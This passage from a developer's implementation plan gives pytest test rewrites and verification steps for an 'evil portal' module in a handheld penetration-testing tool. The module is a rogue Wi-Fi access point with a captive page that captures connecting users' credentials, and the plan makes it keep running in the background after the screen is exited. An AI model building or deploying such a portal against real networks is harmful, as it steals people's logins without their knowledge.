    EVIL_PORTAL_RUNTIME._error = None
    EVIL_PORTAL_RUNTIME._http_server = None
    yield
    EVIL_PORTAL_RUNTIME._running = False
    if EVIL_PORTAL_RUNTIME._http_server is not None:
        try:
            EVIL_PORTAL_RUNTIME._http_server.server_close()
        except Exception:
            pass
        EVIL_PORTAL_RUNTIME._http_server = None
```

- [ ] **Step 2: Replace the test that checks `tool._running`**

Find and replace `test_render_shows_idle_state_before_start`:

```python
def test_render_shows_idle_state_before_start(tool, ctx):
    tool.init(ctx)
    img = Image.new("RGB", (320, 170))
    draw = ScaledDraw(img)
    tool.render(draw, img)
    assert not EVIL_PORTAL_RUNTIME.running
    tool.deinit(ctx)
```

- [ ] **Step 3: Replace `test_ok_on_run_button_starts_portal`**

```python
def test_ok_on_run_button_starts_portal(tool, ctx):
    tool.init(ctx)
    for _ in range(4):
        tool.on_key(ctx, "DOWN")
    assert tool._param_screen.at_run_button
    with unittest.mock.patch.object(EVIL_PORTAL_RUNTIME, "start") as mock_start:
        mock_start.side_effect = lambda **kw: setattr(EVIL_PORTAL_RUNTIME, "_running", True)
        tool.on_key(ctx, "OK")
    assert EVIL_PORTAL_RUNTIME.running
    tool.deinit(ctx)
```

- [ ] **Step 4: Replace `test_ssid_used_from_param_screen_values_when_starting`**

```python
def test_ssid_used_from_param_screen_values_when_starting(tool, ctx):
    tool.init(ctx)
    tool._param_screen.values["ssid"] = "TestNet"
    for _ in range(4):
        tool.on_key(ctx, "DOWN")
    with unittest.mock.patch.object(EVIL_PORTAL_RUNTIME, "start") as mock_start:
        captured: dict = {}
        def capture(**kw):
            captured.update(kw)
            EVIL_PORTAL_RUNTIME._running = True
        mock_start.side_effect = capture
        tool.on_key(ctx, "OK")
    assert captured.get("ssid") == "TestNet"
    tool.deinit(ctx)
```

- [ ] **Step 5: Replace `test_template_used_from_param_screen_values_when_starting`**

```python
def test_template_used_from_param_screen_values_when_starting(tool, ctx):
    tool.init(ctx)
    from tools.wifi.evil_portal import _TEMPLATE_KEYS
    tool._param_screen.values["template"] = _TEMPLATE_KEYS[0]
    for _ in range(4):
        tool.on_key(ctx, "DOWN")
    with unittest.mock.patch.object(EVIL_PORTAL_RUNTIME, "start") as mock_start:
        captured: dict = {}
        def capture(**kw):
            captured.update(kw)
            EVIL_PORTAL_RUNTIME._running = True
        mock_start.side_effect = capture
        tool.on_key(ctx, "OK")
    assert captured.get("template_key") == _TEMPLATE_KEYS[0]
    tool.deinit(ctx)
```

- [ ] **Step 6: Replace `test_ok_in_status_stops_portal` and add BACK test**

```python
def test_ok_in_status_stops_portal(tool, ctx):
    tool.init(ctx)
    for _ in range(4):
        tool.on_key(ctx, "DOWN")
    with unittest.mock.patch.object(EVIL_PORTAL_RUNTIME, "start") as mock_start:
        mock_start.side_effect = lambda **kw: setattr(EVIL_PORTAL_RUNTIME, "_running", True)
        tool.on_key(ctx, "OK")
    assert EVIL_PORTAL_RUNTIME.running
    with unittest.mock.patch.object(EVIL_PORTAL_RUNTIME, "stop") as mock_stop:
        tool.on_key(ctx, "OK")
    mock_stop.assert_called_once()
    tool.deinit(ctx)


def test_back_in_status_keeps_portal_running(tool, ctx):
    """BACK in STATUS must exit the screen WITHOUT stopping the portal."""
    EVIL_PORTAL_RUNTIME._running = True
    tool._nav_init("STATUS")
    result = tool.on_key(ctx, "BACK")
    assert EVIL_PORTAL_RUNTIME.running is True, "portal must still be running after BACK"
    tool.deinit(ctx)
```

- [ ] **Step 7: Replace credential-related tests to use `EVIL_PORTAL_RUNTIME`**

```python
def test_credentials_list_starts_empty(tool, ctx):
    tool.init(ctx)
    assert EVIL_PORTAL_RUNTIME.credentials == []
    tool.deinit(ctx)


def test_capture_credential_stores_entry(tool, ctx):
    tool.init(ctx)
    EVIL_PORTAL_RUNTIME.add_credential(
        "192.168.1.100", {"email": "victim@example.com", "password": "secret123"}, ctx
    )
    creds = EVIL_PORTAL_RUNTIME.credentials
    assert len(creds) == 1
    assert creds[0]["ip"] == "192.168.1.100"
    assert creds[0]["fields"]["email"] == "victim@example.com"
    assert "timestamp" in creds[0]
    tool.deinit(ctx)


def test_capture_credential_multiple(tool, ctx):
    tool.init(ctx)
    EVIL_PORTAL_RUNTIME.add_credential("10.0.0.1", {"username": "alice", "password": "pw1"}, ctx)
    EVIL_PORTAL_RUNTIME.add_credential("10.0.0.2", {"username": "bob", "password": "pw2"}, ctx)
    assert len(EVIL_PORTAL_RUNTIME.credentials) == 2
    tool.deinit(ctx)


def test_capture_credential_concurrent_unique_keys(tool, ctx):
    tool.init(ctx)
    keys: list = []
    keys_lock = threading.Lock()
    original_set = ctx.hal.storage_set

    def tracking_set(c, tid, key, val):
        with keys_lock:
            keys.append(key)
        return original_set(c, tid, key, val)

    ctx.hal.storage_set = tracking_set
    barrier = threading.Barrier(6)

    def do_capture(ip: str) -> None:
        barrier.wait()
        EVIL_PORTAL_RUNTIME.add_credential(ip, {"pass": "x"}, ctx)

    threads = [threading.Thread(target=do_capture, args=(f"10.0.0.{i}",)) for i in range(5)]
    for t in threads:
        t.start()
    barrier.wait()
    for t in threads:
        t.join()

    assert len(set(keys)) == len(keys), f"duplicate storage keys: {keys}"
    tool.deinit(ctx)
```

- [ ] **Step 8: Update scroll test to use runtime**

```python
def test_up_down_scrolls_creds_table(tool, ctx):
    tool.init(ctx)
    EVIL_PORTAL_RUNTIME.add_credential("10.0.0.1", {"user": "a", "pass": "b"}, ctx)
    EVIL_PORTAL_RUNTIME.add_credential("10.0.0.2", {"user": "c", "pass": "d"}, ctx)
    EVIL_PORTAL_RUNTIME.add_credential("10.0.0.3", {"user": "e", "pass": "f"}, ctx)
    for _ in range(4):
        tool.on_key(ctx, "DOWN")
    with unittest.mock.patch.object(EVIL_PORTAL_RUNTIME, "start") as mock_start:
        mock_start.side_effect = lambda **kw: setattr(EVIL_PORTAL_RUNTIME, "_running", True)
        tool.on_key(ctx, "OK")
    tool.on_key(ctx, "RIGHT")
    assert tool._screen_idx == 1
    initial_offset = tool._creds_scroll
    tool.on_key(ctx, "DOWN")
    assert tool._creds_scroll >= initial_offset
    tool.deinit(ctx)


def test_scroll_clamp_uses_total_rows_not_credential_count(tool, ctx):
    tool.init(ctx)
    EVIL_PORTAL_RUNTIME.add_credential("10.0.0.1", {"user": "a", "pass": "1"}, ctx)
    EVIL_PORTAL_RUNTIME.add_credential("10.0.0.2", {"user": "b", "pass": "2"}, ctx)
    EVIL_PORTAL_RUNTIME.add_credential("10.0.0.3", {"user": "c", "pass": "3"}, ctx)
    tool._nav_push("STATUS")
    tool._screen_idx = 1
    for _ in range(10):
        tool.on_key(ctx, "DOWN")
    creds = EVIL_PORTAL_RUNTIME.credentials
    assert tool._creds_scroll > len(creds) - 1
    tool.deinit(ctx)
```

- [ ] **Step 9: Update render tests that inject credentials directly**

```python
def test_render_shows_credential_count(tool, ctx):
    tool.init(ctx)
    EVIL_PORTAL_RUNTIME.add_credential("1.2.3.4", {"password": "x"}, ctx)
    img = Image.new("RGB", (320, 170))
    draw = ScaledDraw(img)
    tool.render(draw, img)
    tool.deinit(ctx)


def test_render_status_screen_does_not_raise(tool, ctx):
    tool.init(ctx)
    EVIL_PORTAL_RUNTIME.add_credential("1.2.3.4", {"password": "x"}, ctx)
    tool._nav_push("STATUS")
    tool._screen_idx = 0
    img = Image.new("RGB", (320, 170))
    draw = ScaledDraw(img)
    tool.render(draw, img)
    tool.deinit(ctx)


def test_render_creds_table_screen_does_not_raise(tool, ctx):
    tool.init(ctx)
    EVIL_PORTAL_RUNTIME.add_credential("1.2.3.4", {"email": "a@b.com", "password": "x"}, ctx)
    EVIL_PORTAL_RUNTIME.add_credential("5.6.7.8", {"email": "c@d.com", "password": "y"}, ctx)
    tool._nav_push("STATUS")
    tool._screen_idx = 1
    img = Image.new("RGB", (320, 170))
    draw = ScaledDraw(img)
    tool.render(draw, img)
    tool.deinit(ctx)


def test_render_status_main_shows_error_when_present(tool, ctx):
    tool.init(ctx)
    EVIL_PORTAL_RUNTIME._error = "hostapd failed: driver error"
    EVIL_PORTAL_RUNTIME._running = False
    tool._nav_push("STATUS")
    tool._screen_idx = 0
    drawn: list = []
    img = Image.new("RGB", (320, 170))
    draw = ScaledDraw(img)
    with unittest.mock.patch.object(
        draw, "text", side_effect=lambda *a, **kw: drawn.append(str(a[1]))
    ):
        tool.render(draw, img)
    error_visible = any(
        "hostapd" in t or "driver" in t or "error" in t.lower() for t in drawn
    )
    assert error_visible, f"Error not shown. Drawn: {drawn}"
    tool.deinit(ctx)
```

- [ ] **Step 10: Update tests that call `tool._stop_portal` and `tool._setup_network`**

These tests validate behavior now owned by `EvilPortalRuntime`. Update them to call the runtime directly:

```python
def test_hostapd_exec_failure_raises_runtime_error(tool, ctx):
    from pathlib import Path as _Path
    _Path("/tmp/flint_portal").mkdir(parents=True, exist_ok=True)
    EVIL_PORTAL_RUNTIME._ssid = "TestNet"
    EVIL_PORTAL_RUNTIME._iface = "wlan0"
    EVIL_PORTAL_RUNTIME._allow_internet = False

    def mock_exec(argv):
        if argv and argv[0] == "hostapd":
            return (1, "hostapd: command not found")
        return (0, "")

    ctx.hal.sys_exec = mock_exec
    EVIL_PORTAL_RUNTIME._write_config = lambda path, content: None
    with pytest.raises(RuntimeError) as exc_info:
        EVIL_PORTAL_RUNTIME._setup_network(ctx)
    assert "hostapd" in str(exc_info.value).lower()


def test_dnsmasq_exec_failure_raises_runtime_error(tool, ctx):
    from pathlib import Path as _Path
    _Path("/tmp/flint_portal").mkdir(parents=True, exist_ok=True)
    EVIL_PORTAL_RUNTIME._ssid = "TestNet"
    EVIL_PORTAL_RUNTIME._iface = "wlan0"
    EVIL_PORTAL_RUNTIME._allow_internet = False

    def mock_exec(argv):
        if argv and argv[0] == "dnsmasq":
            return (1, "dnsmasq: command not found")
        return (0, "")

    ctx.hal.sys_exec = mock_exec
    EVIL_PORTAL_RUNTIME._write_config = lambda path, content: None
    with pytest.raises(RuntimeError) as exc_info:
        EVIL_PORTAL_RUNTIME._setup_network(ctx)
    assert "dnsmasq" in str(exc_info.value).lower()


def test_run_http_server_raises_if_port_80_unavailable(tool, ctx):
    EVIL_PORTAL_RUNTIME._template_html = "<html/>"
    EVIL_PORTAL_RUNTIME._running = True
    with unittest.mock.patch(
        "http.server.HTTPServer", side_effect=PermissionError("Permission denied")
    ):
        with pytest.raises(RuntimeError, match="port 80"):
            EVIL_PORTAL_RUNTIME._run_http_server(ctx)
    EVIL_PORTAL_RUNTIME._running = False


def test_stop_portal_does_not_use_pkill_f(tool, ctx):
    exec_calls: list = []
    ctx.hal.sys_exec = lambda argv: exec_calls.append(list(argv)) or (0, "")
    EVIL_PORTAL_RUNTIME.stop(ctx)
    pkill_f = [c for c in exec_calls if c and c[0] == "pkill" and "-f" in c]
    assert not pkill_f, f"pkill -f is unsafe, found: {pkill_f}"


def test_setup_network_does_not_call_shutil_which(tool, ctx):
    import shutil as _shutil
    EVIL_PORTAL_RUNTIME._ssid = "TestNet"
    EVIL_PORTAL_RUNTIME._iface = "wlan0"
    EVIL_PORTAL_RUNTIME._allow_internet = False
    with unittest.mock.patch.object(
        _shutil, "which", side_effect=AssertionError("shutil.which must not be called")
    ):
        try:
            EVIL_PORTAL_RUNTIME._setup_network(ctx)
        except AssertionError as e:
            pytest.fail(str(e))
        except Exception:
            pass


def test_setup_network_raises_on_ip_link_failure(tool, ctx):
    from pathlib import Path as _Path
    _Path("/tmp/flint_portal").mkdir(parents=True, exist_ok=True)
    EVIL_PORTAL_RUNTIME._ssid = "TestNet"
    EVIL_PORTAL_RUNTIME._iface = "wlan0"
    EVIL_PORTAL_RUNTIME._allow_internet = False

    def mock_exec(argv):
        if argv and argv[0] == "ip":
            return (1, "RTNETLINK answers: Operation not permitted")
        return (0, "")

    ctx.hal.sys_exec = mock_exec
    EVIL_PORTAL_RUNTIME._write_config = lambda path, content: None
    with pytest.raises(RuntimeError):
        EVIL_PORTAL_RUNTIME._setup_network(ctx)


def test_dnsmasq_config_includes_bind_interfaces(tool, ctx):
    EVIL_PORTAL_RUNTIME._ssid = "TestNet"
    EVIL_PORTAL_RUNTIME._iface = "wlan0"
    EVIL_PORTAL_RUNTIME._allow_internet = False
    written: dict = {}
    EVIL_PORTAL_RUNTIME._write_config = lambda path, content: written.update({path: content})
    ctx.hal.sys_exec = lambda argv: (0, "")
    try:
        EVIL_PORTAL_RUNTIME._setup_network(ctx)
    except Exception:
        pass
    assert "bind-interfaces" in written.get("/tmp/flint_portal/dnsmasq.conf", "")


def test_dnsmasq_config_excludes_invalid_server_wildcard(tool, ctx):
    EVIL_PORTAL_RUNTIME._ssid = "TestNet"
    EVIL_PORTAL_RUNTIME._iface = "wlan0"
    EVIL_PORTAL_RUNTIME._allow_internet = False
    written: dict = {}
    EVIL_PORTAL_RUNTIME._write_config = lambda path, content: written.update({path: content})
    ctx.hal.sys_exec = lambda argv: (0, "")
    try:
        EVIL_PORTAL_RUNTIME._setup_network(ctx)
    except Exception:
        pass
    assert "server=/*/" not in written.get("/tmp/flint_portal/dnsmasq.conf", "")


def test_stop_portal_restores_network_via_systemctl(tool, ctx):
    exec_calls: list = []
    ctx.hal.sys_exec = lambda argv: exec_calls.append(list(argv)) or (0, "")
    EVIL_PORTAL_RUNTIME.stop(ctx)
    systemctl_restart = [c for c in exec_calls if c and c[0] == "systemctl" and "restart" in c]
    known_services = {"NetworkManager", "networking", "dhcpcd"}
    restarted = {c[-1] for c in systemctl_restart if c}
    assert restarted & known_services


def test_stop_portal_resets_ip_forward_to_zero(tool, ctx):
    EVIL_PORTAL_RUNTIME._allow_internet = True
    exec_calls: list = []
    ctx.hal.sys_exec = lambda argv: exec_calls.append(list(argv)) or (0, "")
    EVIL_PORTAL_RUNTIME.stop(ctx)
    forward_reset = [c for c in exec_calls if "ip_forward" in " ".join(c) and "=0" in " ".join(c)]
    assert forward_reset


def test_setup_network_without_internet_does_not_add_masquerade(tool, ctx):
    from pathlib import Path as _Path
    _Path("/tmp/flint_portal").mkdir(parents=True, exist_ok=True)
    EVIL_PORTAL_RUNTIME._ssid = "TestNet"
    EVIL_PORTAL_RUNTIME._iface = "wlan0"
    EVIL_PORTAL_RUNTIME._allow_internet = False
    exec_calls: list = []
    EVIL_PORTAL_RUNTIME._write_config = lambda path, content: None
    ctx.hal.sys_exec = lambda argv: exec_calls.append(list(argv)) or (0, "")
    try:
        EVIL_PORTAL_RUNTIME._setup_network(ctx)
    except Exception:
        pass
    assert not [c for c in exec_calls if "MASQUERADE" in c]


def test_setup_network_without_internet_does_not_enable_ip_forward(tool, ctx):
    from pathlib import Path as _Path
    _Path("/tmp/flint_portal").mkdir(parents=True, exist_ok=True)
    EVIL_PORTAL_RUNTIME._ssid = "TestNet"
    EVIL_PORTAL_RUNTIME._iface = "wlan0"
    EVIL_PORTAL_RUNTIME._allow_internet = False
    exec_calls: list = []
    EVIL_PORTAL_RUNTIME._write_config = lambda path, content: None
    ctx.hal.sys_exec = lambda argv: exec_calls.append(list(argv)) or (0, "")
    try:
        EVIL_PORTAL_RUNTIME._setup_network(ctx)
    except Exception:
        pass
    assert not [c for c in exec_calls if "ip_forward" in " ".join(c)]


def test_setup_network_with_internet_enables_ip_forward(tool, ctx):
    from pathlib import Path as _Path
    _Path("/tmp/flint_portal").mkdir(parents=True, exist_ok=True)
    EVIL_PORTAL_RUNTIME._ssid = "TestNet"
    EVIL_PORTAL_RUNTIME._iface = "wlan0"
    EVIL_PORTAL_RUNTIME._allow_internet = True
    exec_calls: list = []
    EVIL_PORTAL_RUNTIME._write_config = lambda path, content: None
    ctx.hal.sys_exec = lambda argv: exec_calls.append(list(argv)) or (0, "")
    try:
        EVIL_PORTAL_RUNTIME._setup_network(ctx)
    except Exception:
        pass
    assert [c for c in exec_calls if "ip_forward" in " ".join(c) and "=1" in " ".join(c)]


def test_setup_network_with_internet_adds_masquerade(tool, ctx):
    from pathlib import Path as _Path
    _Path("/tmp/flint_portal").mkdir(parents=True, exist_ok=True)
    EVIL_PORTAL_RUNTIME._ssid = "TestNet"
    EVIL_PORTAL_RUNTIME._iface = "wlan0"
    EVIL_PORTAL_RUNTIME._allow_internet = True
    exec_calls: list = []
    EVIL_PORTAL_RUNTIME._write_config = lambda path, content: None
    ctx.hal.sys_exec = lambda argv: exec_calls.append(list(argv)) or (0, "")
    try:
        EVIL_PORTAL_RUNTIME._setup_network(ctx)
    except Exception:
        pass
    assert [c for c in exec_calls if "MASQUERADE" in c]
```

- [ ] **Step 11: Add the new persistence tests**

```python
def test_init_navigates_to_status_when_portal_running(tool, ctx):
    """Re-entering the tool while portal is active must land on STATUS."""
    EVIL_PORTAL_RUNTIME._running = True
    tool.init(ctx)
    assert tool.current_view == "STATUS"
    tool.deinit(ctx)


def test_init_navigates_to_config_when_portal_stopped(tool, ctx):
    """Re-entering the tool while portal is stopped must land on CONFIG."""
    EVIL_PORTAL_RUNTIME._running = False
    tool.init(ctx)
    assert tool.current_view == "CONFIG"
    tool.deinit(ctx)


def test_deinit_does_not_stop_portal(tool, ctx):
    """deinit must be a no-op — portal keeps running after tool screen exit."""
    EVIL_PORTAL_RUNTIME._running = True
    tool.init(ctx)
    tool.deinit(ctx)
    assert EVIL_PORTAL_RUNTIME.running is True
    EVIL_PORTAL_RUNTIME._running = False  # cleanup
```

- [ ] **Step 12: Run the tool tests**

```bash
FLINT_MOCK_HAL=1 .venv/bin/pytest tests/test_evil_portal_tool.py -v
```
Expected: all passed

- [ ] **Step 13: Commit**

```bash
git add tests/test_evil_portal_tool.py
git commit -m "test(portal): update tool tests for EvilPortalRuntime delegation, add persistence tests"
```

---

## Task 6: Final verification

- [ ] **Step 1: Run all runtime tests**

```bash
FLINT_MOCK_HAL=1 .venv/bin/pytest tests/test_evil_portal_runtime.py -v
```
Expected: all passed

- [ ] **Step 2: Run all tool tests**

```bash
FLINT_MOCK_HAL=1 .venv/bin/pytest tests/test_evil_portal_tool.py -v
```
Expected: all passed

- [ ] **Step 3: Run full suite**

```bash
FLINT_MOCK_HAL=1 SDL_VIDEODRIVER=dummy SDL_AUDIODRIVER=dummy .venv/bin/pytest --tb=short -q
```
Expected: all passed, no regressions

- [ ] **Step 4: Run lint**

```bash
make lint
```
Expected: no errors

- [ ] **Step 5: Final commit**

```bash
git add -A
git commit -m "feat(portal): evil portal persists as background service after screen exit"
```
